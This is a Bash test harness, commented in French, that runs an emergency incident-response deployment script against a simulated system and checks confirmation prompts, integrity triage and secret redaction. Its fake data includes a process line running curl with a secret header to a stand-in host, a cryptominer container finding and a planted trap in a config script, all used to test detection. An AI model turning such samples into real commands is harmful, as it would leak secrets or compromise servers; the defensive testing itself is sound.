#!/usr/bin/env bash
# Banc d'essai de deploy/urgence.sh (make lint-deploy, job deploy-lint ; conception
# 2026-12-08-alertes-urgence §7, §8, §12) : une copie du dépôt dans un dossier temporaire (dépôt git,
# .release.commit = HEAD), un faux système (SHH_URGENCE_SYSTEME), et chaque commande système
# remplacée par un simulateur qui note ses appels dans $work/appels (SHH_URGENCE_<CMD>). Aucun
# réseau, rien n'est touché sur la machine. On vérifie : aucune action sans la ligne exacte « oui »,
# jamais de redémarrage de la machine, copie du dépôt modifiée → lecture seule, tri (a), (b), (c) de
# l'intégrité, traces d'incident avec les adresses IP mais sans secret, rapport sans IP ni secret,
# couper et remettre, nettoyage du disque, phrase de reconnaissance, effacement des traces.
set -euo pipefail
export LC_ALL=C
here=$(cd "$(dirname "$0")" && pwd)
work=$(mktemp -d)
trap 'rm -rf -- "$work"' EXIT
echec=0
ko() {
	printf 'ÉCHEC : %s\n' "$*" >&2
	echec=1
}

IP=203.0.113.7
SECRET='SECRET-ESSAI-0123456789'
CUR=sha256:$(printf 'a%.0s' {1..64})
PREV=sha256:$(printf 'b%.0s' {1..64})
AUTRE=sha256:$(printf 'c%.0s' {1..64})

# --- Copie du dépôt (dépôt git temporaire) ------------------------------------------------------
dep=$work/depot
mkdir -p "$dep/deploy"
for f in urgence.sh lire-env.sh fichiers-secrets.sh courriel.sh compose.yaml; do
	[ -f "$here/$f" ] && cp "$here/$f" "$dep/deploy/"
done
printf 'copie du dépôt\n' >"$dep/LISEZMOI"
git -C "$dep" init -q
git -C "$dep" add -A
git -C "$dep" -c user.name=essai -c user.email=essai@exemple.test -c commit.gpgsign=false commit -qm essai
git -C "$dep" rev-parse HEAD >"$dep/deploy/.release.commit"
printf '%s\n' "$CUR" >"$dep/deploy/.release"
printf '%s\n' "$PREV" >"$dep/deploy/.release.prev"
U=$dep/deploy/urgence.sh

donnees=$work/donnees
mkdir -p "$donnees/secrets" "$donnees/data"
printf '%s\n' "$SECRET" >"$donnees/secrets/shh_comptes_cle"
SMTP_USER=utilisateur-smtp-essai
JETON=$(printf 'd%.0s' {1..64})
MDP_SAUV=motdepasse-sauvegarde-essai
printf 'user = "sauv:%s"\n' "$MDP_SAUV" >"$work/acces-sauvegarde"
cat >"$dep/deploy/.env" <<EOF
SHH_DOMAIN=exemple.test
SHH_DATA_ROOT=$donnees
SHH_ALERTE_SMTP_USER=$SMTP_USER
SHH_ADMIN_TOKEN_SHA256=$JETON
SHH_SAUVEGARDE_ACCES=$work/acces-sauvegarde
SHH_ALERTE_A=proprio@exemple.test
SHH_SAUVEGARDE_URL=$SMTP_USER-suite
SHH_ALERTE_SMTP_HOST=smtp.exemple.test
SHH_ALERTE_FROM=alertes@exemple.test
EOF
chmod 0600 "$dep/deploy/.env"

# Faux système (fichiers lus par urgence.sh).
sys=$work/sys
mkdir -p "$sys/etc/cron.d" "$sys/root/.ssh" "$sys/var/log" "$sys/var/lib/shhdrop-ssh" "$sys/proc" "$sys/etc/shhdrop"
printf 'root:x:0:0:root:/root:/bin/bash\n' >"$sys/etc/passwd"
printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexemple proprietaire\n' >"$sys/root/.ssh/authorized_keys"
printf '17 * * * * root cd / && run-parts --report /etc/cron.hourly\n' >"$sys/etc/crontab"
printf 'ext4 1 0 - Live 0x0\n' >"$sys/proc/modules"
# Mises à jour du jour, juste après minuit : toujours passées (à 06:12, l'essai échouait avant
# cette heure : programme « modifié dans le futur », plus récent que le repère de l'enquête).
# Avant 00:11, la date de changement (ctime) des programmes créés par l'essai tomberait à moins de
# 10 min de ces mises à jour (enquete_binaire) : on attend 00:11.
depuis_minuit=$(($(date +%s) - $(date -d "$(date +%F) 00:00:00" +%s)))
if [ "$depuis_minuit" -lt 660 ]; then sleep $((661 - depuis_minuit)); fi
aujourdhui=$(date '+%Y-%m-%d')
printf '%s 00:00:01 upgrade outil:amd64 1.0-1 1.0-2\n%s 00:00:02 status installed outil:amd64 1.0-2\n%s 00:00:03 upgrade sudo:amd64 1.9-1 1.9-2\n' \
	"$aujourdhui" "$aujourdhui" "$aujourdhui" >"$sys/var/log/dpkg.log"

# --- Simulateur de commandes ---------------------------------------------------------------------
# Modes (fichiers de $work) : conteneurs (arretes, marche, absents), image (bonne, autre),
# integ (propre, a, b, c).
cat >"$work/sim" <<EOF
#!/usr/bin/env bash
w=$work
nom=\$1
shift
printf '%s %s\n' "\$nom" "\$*" >>"\$w/appels"
mode() { cat "\$w/\$1" 2>/dev/null || echo "\$2"; }
case "\$nom \$*" in
"docker ps -aq"*service=shhdrop*) [ "\$(mode conteneurs arretes)" = absents ] || echo c-shhdrop ;;
"docker ps -aq"*service=caddy*) [ "\$(mode conteneurs arretes)" = absents ] || echo c-caddy ;;
"docker inspect"*c-shhdrop)
	e=exited; [ "\$(mode conteneurs arretes)" = marche ] && e=running
	ref=ghcr.io/skoow/shhgone@$CUR; [ "\$(mode image bonne)" = autre ] && ref=ghcr.io/skoow/shhgone@$AUTRE
	echo "\$e \$ref id-\${ref: -8}" ;;
"docker inspect"*c-caddy)
	e=exited; [ "\$(mode conteneurs arretes)" = marche ] && e=running
	echo "\$e ghcr.io/skoow/shhgone@$CUR id-${CUR: -8}" ;;
"docker compose"*" up "*) [ "\$(mode compose ok)" = echec ] && exit 1 ;;
"docker ps -q"*service=caddy*) [ "\$(mode conteneurs arretes)" = marche ] && echo c-caddy ;;
"docker ps -q"*service=relais-turn*) [ "\$(mode conteneurs arretes)" = marche ] && echo c-turn ;;
"docker stop"*) [ "\$(mode stop ok)" = echec ] && { echo "Error response from daemon: arrêt impossible"; exit 1; } ;;
"docker inspect c-shhdrop") echo '[{"Id":"c-shhdrop","Image":"sha256:suspecte"}]' ;;
"ss -Hltnu") [ "\$(mode ecoute vide)" = 443 ] && echo "tcp LISTEN 0 4096 0.0.0.0:443 0.0.0.0:*"; echo "tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:*" ;;
"docker image inspect"*) ref=\${*: -1}; echo "id-\${ref: -8}" ;;
"docker ps -a --format"*) echo "shhdrop-shhdrop-1 exited Exited (1) 3 minutes ago" ;;
"integrite verifier --sans-courriel")
	case \$(mode integ propre) in
	propre)
		# Comme le vrai integrite.sh : un contrôle propre avance dernier-ok.
		mkdir -p "$sys/var/lib/shhdrop-integrite" && date +%s >"$sys/var/lib/shhdrop-integrite/dernier-ok"
		echo "intégrité : rien de changé (base 1111-2222-3333-4444)" ;;
	a) printf 'Raison : Des fichiers du système ont changé.\n\nEn cause (chemins et contrôles seulement, jamais de contenu) :\n- conteneur shhdrop-shhdrop-1 : ne tourne pas sur l%simage ghcr.io/skoow/shhgone@$CUR (empreinte différente)\n\nBase d%sintégrité : 1111\n' "'" "'" ;;
	b) printf 'Raison : Des fichiers du système ont changé.\n\nEn cause (chemins et contrôles seulement, jamais de contenu) :\n- ajouté : /usr/bin/nouvel-outil\n- changé : /etc/outil/outil.conf\n\nBase d%sintégrité : 1111\n' "'" ;;
	c) printf 'Raison : Des fichiers du système ont changé.\n\nEn cause (chemins et contrôles seulement, jamais de contenu) :\n- changé : /usr/sbin/sshd\n- changé-droits : /etc/passwd\n\nBase d%sintégrité : 1111\n' "'" ;;
	cb) printf 'En cause :\n- ajouté : /usr/bin/nouvel-outil\n- changé : /usr/sbin/sshd\n\n' ;;
	glob) printf 'En cause :\n- ajouté : /usr/bin/sud?\n\n' ;;
	panne) echo "intégrité : un autre contrôle d'intégrité est en cours" >&2; exit 1 ;;
	ac) printf 'En cause :\n- conteneur shhdrop-shhdrop-1 : ne tourne pas sur l%simage x (empreinte différente)\n- changé : /etc/sudoers\n\n' "'" ;;
	piege) printf 'En cause :\n- changé : piège n°1\n\n' ;;
	etranger) printf 'En cause :\n- conteneur mineur : image xmrig/xmrig:latest inattendue (pas la version vérifiée par deploy.sh)\n\n' ;;
	etranger-nom) printf 'En cause :\n- conteneur shhdrop-shhdrop-2 : image xmrig/xmrig:latest inattendue (pas la version vérifiée par deploy.sh)\n\n' ;;
	etranger-sain) printf 'En cause :\n- conteneur porte : ne tourne pas sur l%simage ghcr.io/skoow/shhgone@$CUR (empreinte différente)\n\n' "'" ;;
	ancienne) printf 'En cause :\n- conteneur shhdrop-shhdrop-1 : image ghcr.io/skoow/shhgone@$PREV inattendue (pas la version vérifiée par deploy.sh)\n\n' ;;
	dossier) printf 'En cause :\n- changé-droits : dossier d%sun piège\n\n' "'" ;;
	esac ;;
"integrite refaire"*)
	if [ "\$1" = refaire ] && [ "\$2" = --attendu ]; then cp "\$3" "\$w/attendu-vu"; fi
	echo "Nouvelle base d'intégrité du serveur." ;;
"deploy admin unfreeze") [ "\$(mode unfreeze ok)" = echec ] && { echo "unfreeze : refusé"; exit 1; } ;;
"deploy health") echo '{"ok":true,"refus_debit":0,"refus_capacite":0}' ;;
"deploy --apres-tri "*) cp "\$2" "\$w/deploy-attendu"; [ "\$3" = "$CUR" ] || exit 1 ;;
"secret --liste")
	echo "Secrets (valeurs jamais affichées) :"
	echo "  alerte_smtp_mdp      présent     alertes : mot de passe SMTP"
	echo "  tirés par la machine elle-même (rien à taper) :"
	echo "  shh_comptes_cle      présent    compte : clé du serveur (tirée par deploy.sh)"
	echo "  secret_essai_banc    présent    essai" ;;
"dpkg -S /usr/bin/nouvel-outil") echo "outil: /usr/bin/nouvel-outil" ;;
"dpkg -S /etc/outil/outil.conf") echo "outil: /etc/outil/outil.conf" ;;
"dpkg -S /usr/sbin/sshd") echo "openssh-server: /usr/sbin/sshd" ;;
"dpkg -S /usr/bin/sud?") echo "sudo: /usr/bin/sudo" ;;
"dpkg --verify"*) [ "\$(mode verify propre)" = sale ] && echo "??5??????   /usr/bin/nouvel-outil" ;;
"ss "*) echo "tcp ESTAB 0 0 [::ffff:192.0.2.10]:443 $IP:51234 users:((\"caddy\",pid=7,fd=3))" ;;
"ps "*) printf '  1     0 root     /usr/sbin/sshd -D\n 99     1 root     curl -H %s https://exemple.test\n 98     1 root     outil %s %s %s\n' "$SECRET" "$SMTP_USER-suite" "$JETON" "$MDP_SAUV" ;;
"who"*) echo "debian pts/0 2026-12-08 10:00 ($IP)" ;;
"last "*) echo "debian pts/0 $IP Tue Dec  8 10:00 still logged in" ;;
"journalctl "*) echo "déc. 08 10:00:00 sshd[42]: Accepted publickey for debian from $IP port 51234" ;;
"df --output"*) printf 'Use%%\n 40%%\n' ;;
"df "*) printf 'Filesystem Size Used Avail Use%% Mounted on\n/dev/sda1 20G 8G 12G 40%% /\n' ;;
"uptime "*) echo "2026-12-08 09:58:00" ;;
"timedatectl "*) echo yes ;;
esac
exit 0
EOF
printf '#!/usr/bin/env bash\ncase "$*" in *--upgradable*) echo "x/noble-security 2 amd64" ;; *) echo "E: miroir injoignable"; exit 100 ;; esac\n' >"$work/sim-apt"
chmod +x "$work/sim" "$work/sim-apt"
for c in DOCKER SYSTEMCTL SS LAST JOURNALCTL DF DU INTEGRITE DEPLOY APT SMARTCTL TIMEDATECTL PS WHO \
	DPKG SECRET DEVERROUILLER UPTIME DIG CURL CERT LSBLK SSHKEYGEN IPS PIEGES AUDITCTL; do
	n=${c,,}
	export "SHH_URGENCE_$c=$work/sim $n \"\$@\""
done
export SHH_URGENCE_ID='echo 0' SHH_URGENCE_MONTE='true'
export SHH_URGENCE_RACINE=$work/rapports SHH_URGENCE_SYSTEME=$sys SHH_ALERTE_ETAT=$work/etat SHH_ALERTE_ETAT_SECOURS=$work/secours
# Mémoire (/run) : traces de repli (disque plein) et dossier de travail de l'enquête ; verrous V1
# et V2 (copie sur un commit signé plus récent que le commit installé).
mkdir -p "$work/run"
export SHH_URGENCE_RUN=$work/run SHH_URGENCE_SIGNATAIRES=$work/signataires SHH_URGENCE_COMMIT_INSTALLE=$work/commit-installe
# E-mails (traces prises) : simulés, jamais envoyés.
export SHH_COURRIEL_ENVOI="cat >>$work/courriels"
unset SHH_ENV_FILE

# lancer <entrée (printf %b) | -> <arguments…> : sortie dans $work/sortie, code dans $code,
# appels dans $work/appels (« - » : entrée /dev/null).
code=0
lancer() {
	local entree=$1
	shift
	: >"$work/appels"
	code=0
	if [ "$entree" = - ]; then
		"$U" "$@" </dev/null >"$work/sortie" 2>&1 || code=$?
	else
		printf '%b' "$entree" | "$U" "$@" >"$work/sortie" 2>&1 || code=$?
	fi
}
mode() { printf '%s\n' "$2" >"$work/$1"; }
modes_defaut() {
	mode conteneurs arretes
	mode image bonne
	mode integ propre
	mode verify propre
	mode compose ok
	mode unfreeze ok
	mode stop ok
	mode ecoute vide
	rm -f "$work/attendu-vu" "$work/deploy-attendu" "$work/courriels"
}
appele() { grep -qF -- "$1" "$work/appels"; }
dit() { grep -qF -- "$1" "$work/sortie"; }
dernier_rapport() { { find "$work/rapports" -name "*-$1.txt" 2>/dev/null || true; } | sort | tail -n 1; }
dossiers_traces() { find "$donnees/urgence" -mindepth 1 -maxdepth 1 -type d -name '2*' 2>/dev/null || true; }
ACTIONS='up -d|prune|freeze|docker stop|disable --now|enable --now|refaire|restart|start |upgrade|deverrouiller|tag |rm |poser|commit'

if [ ! -f "$U" ]; then
	echo "test-urgence : deploy/urgence.sh absent" >&2
	exit 1
fi

# --- Génériques --------------------------------------------------------------------------------
# --cas : exactement la liste CAS_URGENCE de alerte.sh.
modes_defaut
attendu=$(sed -n 's/^CAS_URGENCE="\(.*\)"$/\1/p' "$here/alerte.sh" | tr ' ' '\n')
lancer - --cas
[ "$code" = 0 ] || ko "--cas : code $code"
[ "$(cat "$work/sortie")" = "$attendu" ] || ko "--cas : liste différente de CAS_URGENCE (alerte.sh) : $(tr '\n' ' ' <"$work/sortie")"

# cas_inconnu : code 64, liste sur la sortie d'erreur.
: >"$work/appels"
code=0
"$U" inconnu </dev/null >"$work/sortie" 2>"$work/erreur" || code=$?
[ "$code" = 64 ] || ko "cas_inconnu : code $code"
if ! { grep -qx 'hors-ligne' "$work/erreur" && grep -qx 'traces' "$work/erreur"; }; then ko "cas_inconnu : liste absente de la sortie d'erreur"; fi
[ ! -s "$work/appels" ] || ko "cas_inconnu : commandes lancées"
lancer - || true
[ "$code" = 64 ] || ko "sans cas : code $code"
# Arguments en trop ou inconnus : usage (64), rien de lancé.
for a in "remettre --autre" "disque x" "traces vider" "integrite --force"; do
	# shellcheck disable=SC2086 # deux arguments
	lancer 'oui\n' $a
	[ "$code" = 64 ] || ko "arguments ($a) : code $code"
	[ ! -s "$work/appels" ] || ko "arguments ($a) : commandes lancées"
done

# jamais_reboot
if grep -nE '\b(reboot|shutdown|poweroff|init 6)\b' "$here/urgence.sh"; then ko "jamais_reboot : mot interdit dans urgence.sh"; fi

# Variables d'essai refusées dans deploy/.env (elles remplacent une commande lancée en root).
cp "$dep/deploy/.env" "$work/env.sauve"
printf 'SHH_URGENCE_DOCKER=true\n' >>"$dep/deploy/.env"
lancer 'oui\n' disque
[ "$code" != 0 ] || ko "env : SHH_URGENCE_DOCKER acceptée dans deploy/.env"
! appele "docker" || ko "env : commandes lancées malgré deploy/.env refusé"
grep -qF "urgence.sh couper" "$work/sortie" || ko "env : « couper reste possible » non dit"
# env_couper : deploy/.env refusé ou absent, copie vérifiée ou non : couper reste permis et dit.
for m in refuse absent absent-modifiee; do
	modes_defaut
	mode conteneurs marche
	[ "$m" = refuse ] || rm -f "$dep/deploy/.env"
	[ "$m" != absent-modifiee ] || printf 'modifié\n' >>"$dep/LISEZMOI"
	lancer 'oui\n' couper
	if ! { appele "docker stop c-caddy" && dit "Site et appels coupés"; }; then ko "env_couper ($m) : code $code, $(cat "$work/sortie")"; fi
	! appele freeze || ko "env_couper ($m) : deploy.sh lancé"
done
git -C "$dep" checkout -q -- LISEZMOI
cp "$work/env.sauve" "$dep/deploy/.env"
rm -rf "$work/etat"

# refus_sans_oui : chaque cas, réponses o, « ouii », « non », vide, fin de l'entrée : aucune action,
# ni ss ni last, aucune trace ; code 0, 1 ou 2.
mkdir -p "$donnees/urgence/20260101-000000"
for integ in propre b c; do
	for cas in hors-ligne volume redemarre integrite couper remettre disque sauvegarde certificat domaine \
		materiel systeme ssh-inconnue restauration phrase reglages traces "traces effacer" enquete pieges "pieges poser"; do
		for e in 'o\n' 'ouii\n' ' non \n' '\n' -; do
			modes_defaut
			mode integ "$integ"
			# shellcheck disable=SC2086 # « traces effacer » : deux arguments
			lancer "$e" $cas
			case $code in 0 | 1 | 2) ;; *) ko "refus_sans_oui ($cas, $integ, « $e ») : code $code" ;; esac
			if grep -qE "$ACTIONS" "$work/appels"; then
				ko "refus_sans_oui ($cas, $integ, « $e ») : action lancée : $(grep -E "$ACTIONS" "$work/appels" | sed -n 1p)"
			fi
			if grep -qE '^(ss|last|who) ' "$work/appels"; then ko "refus_sans_oui ($cas, $integ, « $e ») : ss, last ou who lancé"; fi
			[ "$(dossiers_traces | wc -l)" = 1 ] || ko "refus_sans_oui ($cas, $integ, « $e ») : traces écrites ou effacées"
			[ ! -e "$work/etat/couper-volontaire" ] || ko "refus_sans_oui ($cas) : drapeau couper-volontaire écrit"
			! grep -q SHH_ALERTE_PHRASE "$dep/deploy/.env" || ko "refus_sans_oui ($cas) : phrase écrite"
			! grep -qE '^SHH_(SERVEUR_ECHEANCE|ALERTE_DKIM_SELECTEURS)=' "$dep/deploy/.env" || ko "refus_sans_oui ($cas) : réglage écrit"
		done
	done
done
rm -rf "$donnees/urgence" "$work/etat"

# copie_modifiee : un fichier suivi modifié → avertissement, lecture seule, code 2.
modes_defaut
printf 'modifié\n' >>"$dep/LISEZMOI"
lancer 'oui\n' hors-ligne
dit "ce script a pu être modifié" || ko "copie_modifiee : avertissement absent"
[ "$code" = 2 ] || ko "copie_modifiee : code $code"
if grep -E "$ACTIONS|^integrite |^deploy " "$work/appels"; then ko "copie_modifiee : action ou script du dépôt lancé"; fi
# Couper reste permis (A7) : docker et systemctl seulement, aucun script du dépôt (pas de freeze).
mode conteneurs marche
lancer 'oui\n' couper
if ! { [ "$code" = 2 ] && ! appele freeze && appele "docker stop c-caddy"; }; then ko "copie_modifiee : couper refusé ou deploy.sh lancé (code $code) : $(cat "$work/appels")"; fi
dit "couper reste permis" || ko "copie_modifiee : couper permis sans le dire"
rm -rf "$work/etat"
mode conteneurs arretes
git -C "$dep" checkout -q -- LISEZMOI
# Copie modifiée : aucun script du dépôt n'est chargé (lire-env.sh piégé ne s'exécute pas).
printf ': >"%s/charge"\n' "$work" >>"$dep/deploy/lire-env.sh"
lancer 'oui\n' hors-ligne
dit "ce script a pu être modifié" || ko "copie_modifiee (lire-env.sh) : avertissement absent"
[ ! -e "$work/charge" ] || ko "copie_modifiee : lire-env.sh de la copie modifiée chargé"
git -C "$dep" checkout -q -- deploy/lire-env.sh
# Commit installé différent de HEAD : pareil.
c=$(cat "$dep/deploy/.release.commit")
printf '%s\n' "$(printf 'f%.0s' {1..40})" >"$dep/deploy/.release.commit"
lancer 'oui\n' disque
if ! { dit "ce script a pu être modifié" && [ "$code" = 2 ] && ! appele prune; }; then ko "copie_modifiee : commit installé différent non vu"; fi
printf '%s\n' "$c" >"$dep/deploy/.release.commit"

# --- Cas ---------------------------------------------------------------------------------------
# hors_ligne_relance : conteneurs arrêtés, image = .release → relance (sans recréer), puis santé.
modes_defaut
lancer 'oui\n' hors-ligne
appele "compose -f $dep/deploy/compose.yaml up -d --no-recreate shhdrop caddy" || ko "hors_ligne_relance : relance absente : $(cat "$work/appels")"
{ grep -n 'up -d' "$work/appels" || true; } | sed -n 1p | cut -d: -f1 >"$work/n-up"
n_sante=$({ grep -n 'deploy health' "$work/appels" || true; } | tail -n 1 | cut -d: -f1)
if ! { [ -n "$n_sante" ] && [ -s "$work/n-up" ] && [ "$n_sante" -gt "$(cat "$work/n-up")" ]; }; then ko "hors_ligne_relance : santé non vérifiée après la relance"; fi
[ "$code" = 0 ] || ko "hors_ligne_relance : code $code"
! appele "deploy diagnose" || ko "hors_ligne_relance : diagnose lancé (il arrête le serveur)"
# Site coupé volontairement : Caddy n'est pas relancé.
mkdir -p "$work/etat" && date +%s >"$work/etat/couper-volontaire"
lancer 'oui\n' hors-ligne
! appele "shhdrop caddy" || ko "hors_ligne : Caddy relancé malgré couper-volontaire"
rm -f "$work/etat/couper-volontaire"

# hors_ligne_image_autre : image différente → cas integrite.
modes_defaut
mode image autre
lancer '\n' hors-ligne
appele "integrite verifier" || ko "hors_ligne_image_autre : cas integrite non lancé"
! appele "up -d" || ko "hors_ligne_image_autre : relance d'une image inconnue"

# tri_b : mises à jour Debian → b, puis refaire après oui.
modes_defaut
mode integ b
lancer 'oui\n' integrite
dit "Tri : (b)" || ko "tri_b : tri absent : $(grep Tri "$work/sortie")"
appele "mises à jour Debian du $aujourdhui" || ko "tri_b : refaire absent : $(grep refaire "$work/appels")"
[ "$code" = 0 ] || ko "tri_b : code $code"
appele "integrite refaire --attendu" || ko "tri_b : refaire sans la liste attendue"
printf 'ajouté : /usr/bin/nouvel-outil\nchangé : /etc/outil/outil.conf\n' >"$work/attendu-b"
cmp -s "$work/attendu-b" "$work/attendu-vu" || ko "tri_b : liste attendue « $(cat "$work/attendu-vu" 2>/dev/null) »"
[ -z "$(dossiers_traces)" ] || ko "tri_b : traces prises hors incident"
! grep -qE '^(ss|last|who) ' "$work/appels" || ko "tri_b : ss, last ou who lancé"
# Paquet absent de dpkg.log : (c).
mv "$sys/var/log/dpkg.log" "$work/dpkg.log"
lancer '\n' integrite
dit "Tri : (c)" || ko "tri_b : sans dpkg.log, pas (c)"
# Mise à jour dans le journal déjà tourné : (b) quand même.
cp "$work/dpkg.log" "$sys/var/log/dpkg.log.1"
lancer '\n' integrite
dit "Tri : (b)" || ko "tri_b : dpkg.log.1 non lu"
rm -f "$sys/var/log/dpkg.log.1"
mv "$work/dpkg.log" "$sys/var/log/dpkg.log"
rm -rf "$donnees/urgence" "$work/etat/compromission"

# Chemin avec un caractère de motif (dpkg -S lit un glob ; integrite.sh écrit « ? » pour un
# caractère non imprimable) : (c), jamais (b). dpkg --verify non vide : (c).
modes_defaut
mode integ glob
lancer 'oui\n' integrite
dit "Tri : (c)" || ko "tri_glob : pas (c) : $(grep Tri "$work/sortie")"
! appele refaire || ko "tri_glob : refaire lancé"
! appele "dpkg -S /usr/bin/sud?" || ko "tri_glob : dpkg -S lancé avec un motif"
modes_defaut
mode integ b
mode verify sale
lancer 'oui\n' integrite
dit "Tri : (c)" || ko "tri_verify : dpkg --verify non vide, pas (c)"
! appele refaire || ko "tri_verify : refaire lancé"
rm -rf "$donnees/urgence" "$work/etat"
# Contrôle impossible (verrou, erreur) : code 1, aucune compromission notée.
modes_defaut
mode integ panne
lancer 'oui\n' integrite
dit "Contrôle d'intégrité impossible" || ko "integ_panne : message absent"
[ "$code" = 1 ] || ko "integ_panne : code $code"
[ ! -e "$work/etat/compromission" ] && [ ! -e "$donnees/urgence/compromission" ] || ko "integ_panne : compromission notée"
! appele "docker stop" || ko "integ_panne : site coupé"
lancer 'oui\n' volume
[ "$code" = 1 ] && [ ! -e "$work/etat/compromission" ] || ko "integ_panne (volume) : code $code ou compromission notée"
rm -rf "$donnees/urgence" "$work/etat"

# Mélanges : une seule différence hors (a) et (b) suffit pour (c).
for m in cb ac; do
	modes_defaut
	mode integ "$m"
	lancer '\n' integrite
	dit "Tri : (c)" || ko "tri mélangé ($m) : pas (c) : $(grep Tri "$work/sortie")"
	[ "$code" = 2 ] || ko "tri mélangé ($m) : code $code"
done
rm -rf "$donnees/urgence" "$work/etat"

# tri_a : image seule → code 2, couper, traces, puis remise de la version signée proposée.
modes_defaut
mode integ a
mode conteneurs marche
lancer 'oui\n' integrite
dit "Tri : (a)" || ko "tri_a : tri absent"
[ "$code" = 2 ] || ko "tri_a : code $code"
if ! { appele "admin freeze" && appele "docker stop c-caddy"; }; then ko "tri_a : couper non fait"; fi
[ -n "$(dossiers_traces)" ] || ko "tri_a : traces absentes"
dit "Remettre vite la version signée" || ko "tri_a : remise de la version signée non proposée"
! appele "deploy --apres-tri" || ko "tri_a : remise faite sans second oui"
[ -f "$donnees/urgence/compromission" ] || ko "tri_a : compromission non notée"
rm -rf "$donnees/urgence" "$work/etat"
# Second oui : la version signée est réinstallée.
lancer 'oui\noui\n' integrite
appele "deploy --apres-tri" || ko "tri_a : version signée non réinstallée après le second oui"
rm -rf "$donnees/urgence" "$work/etat"
# tri_a_preprod (M4) : version de préproduction en service (deploy/.release « preprod:… ») :
# deploy.sh --apres-tri ne la remet pas (sha256 ou rollback seulement) : remise non proposée, dit.
printf 'preprod:essai\n' >"$dep/deploy/.release"
lancer 'oui\noui\n' integrite
dit "Tri : (a)" || ko "tri_a_preprod : pas (a) ($(grep Tri "$work/sortie"))"
! dit "Remettre vite la version signée maintenant" || ko "tri_a_preprod : remise proposée"
! appele "deploy --apres-tri" || ko "tri_a_preprod : deploy.sh --apres-tri lancé"
dit "Remise de la version signée NON proposée : une version de préproduction" || ko "tri_a_preprod : raison non dite"
printf '%s\n' "$CUR" >"$dep/deploy/.release"
rm -rf "$donnees/urgence" "$work/etat"

# tri_etranger (I4) : un conteneur qui n'est pas un des nôtres (nom hors du projet, ou image
# étrangère sous un de nos noms) : (c), jamais (a), aucune remise rapide (le conteneur reste pour
# l'enquête). Notre propre image signée, plus ancienne, sur le service du site : (a).
for m in etranger etranger-nom etranger-sain; do
	modes_defaut
	mode integ "$m"
	mode conteneurs marche
	lancer 'oui\noui\n' integrite
	dit "Tri : (c)" || ko "tri_etranger ($m) : pas (c) : $(grep -E 'Tri' "$work/sortie")"
	! dit "Remettre vite la version signée" || ko "tri_etranger ($m) : remise rapide proposée"
	! appele "deploy --apres-tri" || ko "tri_etranger ($m) : version remise"
	rm -rf "$donnees/urgence" "$work/etat"
done
modes_defaut
mode integ ancienne
mode conteneurs marche
lancer 'oui\n' integrite
dit "Tri : (a)" || ko "tri_a (ancienne image signée) : pas (a) : $(grep -E 'Tri' "$work/sortie")"
rm -rf "$donnees/urgence" "$work/etat"

# tri_c : sshd changé → code 2, traces, pas de remise, tableau des accès.
modes_defaut
mode integ c
mode conteneurs marche
lancer 'oui\noui\n' integrite
dit "Tri : (c)" || ko "tri_c : tri absent"
[ "$code" = 2 ] || ko "tri_c : code $code"
[ -n "$(dossiers_traces)" ] || ko "tri_c : traces absentes"
! dit "Remettre vite la version signée" || ko "tri_c : remise proposée"
if ! { ! appele "deploy --apres-tri" && ! appele "rollback"; }; then ko "tri_c : version remise"; fi
for a in alerte_smtp_mdp shh_comptes_cle secret_essai_banc "clé SSH" GitHub registraire OVH; do
	grep -F -- "$a" "$work/sortie" | grep -c '^- ' >/dev/null || ko "tri_c : accès « $a » absent du tableau"
done
dit "Accès à changer" || ko "tri_c : titre du tableau absent"

# traces_droits : propriétaire, droits et dates du fichier dont les droits ont changé.
grep -q '/etc/passwd [^ ]*:[^ ]* [0-7]* modifié ' "$(dossiers_traces | sed -n 1p)/fichiers.txt" || ko "traces_droits : /etc/passwd sans droits ni dates"

# traces_ip : traces avec l'IP, rapport sans IP ; aucun secret ; empreintes affichées.
t=$(dossiers_traces | sed -n 1p)
grep -rqF "$IP" "$t" || ko "traces_ip : IP absente des traces"
r=$(dernier_rapport integrite)
[ -n "$r" ] || ko "traces_ip : rapport absent"
if [ -n "$r" ]; then
	grep -qF '[IP masquée]' "$r" || ko "traces_ip : [IP masquée] absent du rapport"
	! grep -qF "$IP" "$r" || ko "traces_ip : IP dans le rapport"
	[ "$(stat -c %a "$r")" = 600 ] || ko "traces_ip : rapport en $(stat -c %a "$r")"
fi
! grep -rqF "SECRET-ESSAI" "$t" "$work/rapports" || ko "traces_ip : secret écrit"
for v in "$SMTP_USER" "$JETON" "$MDP_SAUV" "[secret retiré]-suite"; do
	! grep -rqF -- "$v" "$t" "$work/rapports" "$work/sortie" || ko "traces_ip : valeur de deploy/.env écrite ou affichée ($v)"
done
! grep -qF "SECRET-ESSAI" "$work/sortie" || ko "traces_ip : secret affiché"
! grep -qF "$IP" "$work/sortie" || ko "traces_ip : IP affichée"
[ "$(stat -c %a "$t")" = 700 ] || ko "traces_ip : dossier des traces en $(stat -c %a "$t")"
# traces_manifeste (A11) : un seul manifeste SHA256SUMS de tous les fichiers des traces
# (sous-dossiers compris) ; seule son empreinte est affichée, et envoyée par e-mail.
if [ ! -s "$t/SHA256SUMS" ]; then ko "traces_manifeste : SHA256SUMS absent"; else
	(cd "$t" && sha256sum --quiet -c SHA256SUMS) || ko "traces_manifeste : sha256sum -c en échec"
	n_f=$(find "$t" -type f ! -name SHA256SUMS | wc -l)
	[ "$(grep -c . "$t/SHA256SUMS")" = "$n_f" ] || ko "traces_manifeste : $(grep -c . "$t/SHA256SUMS") lignes pour $n_f fichiers"
	for f in processus.txt reseau.txt enquete.txt; do grep -qF "  ./$f" "$t/SHA256SUMS" || ko "traces_manifeste : $f absent du manifeste"; done
	h=$(sha256sum <"$t/SHA256SUMS" | cut -d' ' -f1)
	dit "$h" || ko "traces_manifeste : empreinte du manifeste non affichée"
	[ "$(grep -oE '\b[0-9a-f]{64}\b' "$work/sortie" | sort -u | wc -l)" = 1 ] || ko "traces_manifeste : plus d'une empreinte à recopier"
	grep -qF "$h" "$work/courriels" 2>/dev/null || ko "traces_manifeste : empreinte non envoyée par e-mail"
	! grep -qF "$IP" "$work/courriels" 2>/dev/null || ko "traces_manifeste : IP dans l'e-mail"
	[ "$(stat -c %a "$t/SHA256SUMS")" = 600 ] || ko "traces_manifeste : SHA256SUMS en $(stat -c %a "$t/SHA256SUMS")"
fi
# Enquête lancée après les traces (cas (c)), dans le même dossier.
[ -s "$t/enquete.txt" ] || ko "tri_c : enquête absente des traces"
for f in reseau processus last sshd cles crontabs utilisateurs modules services; do
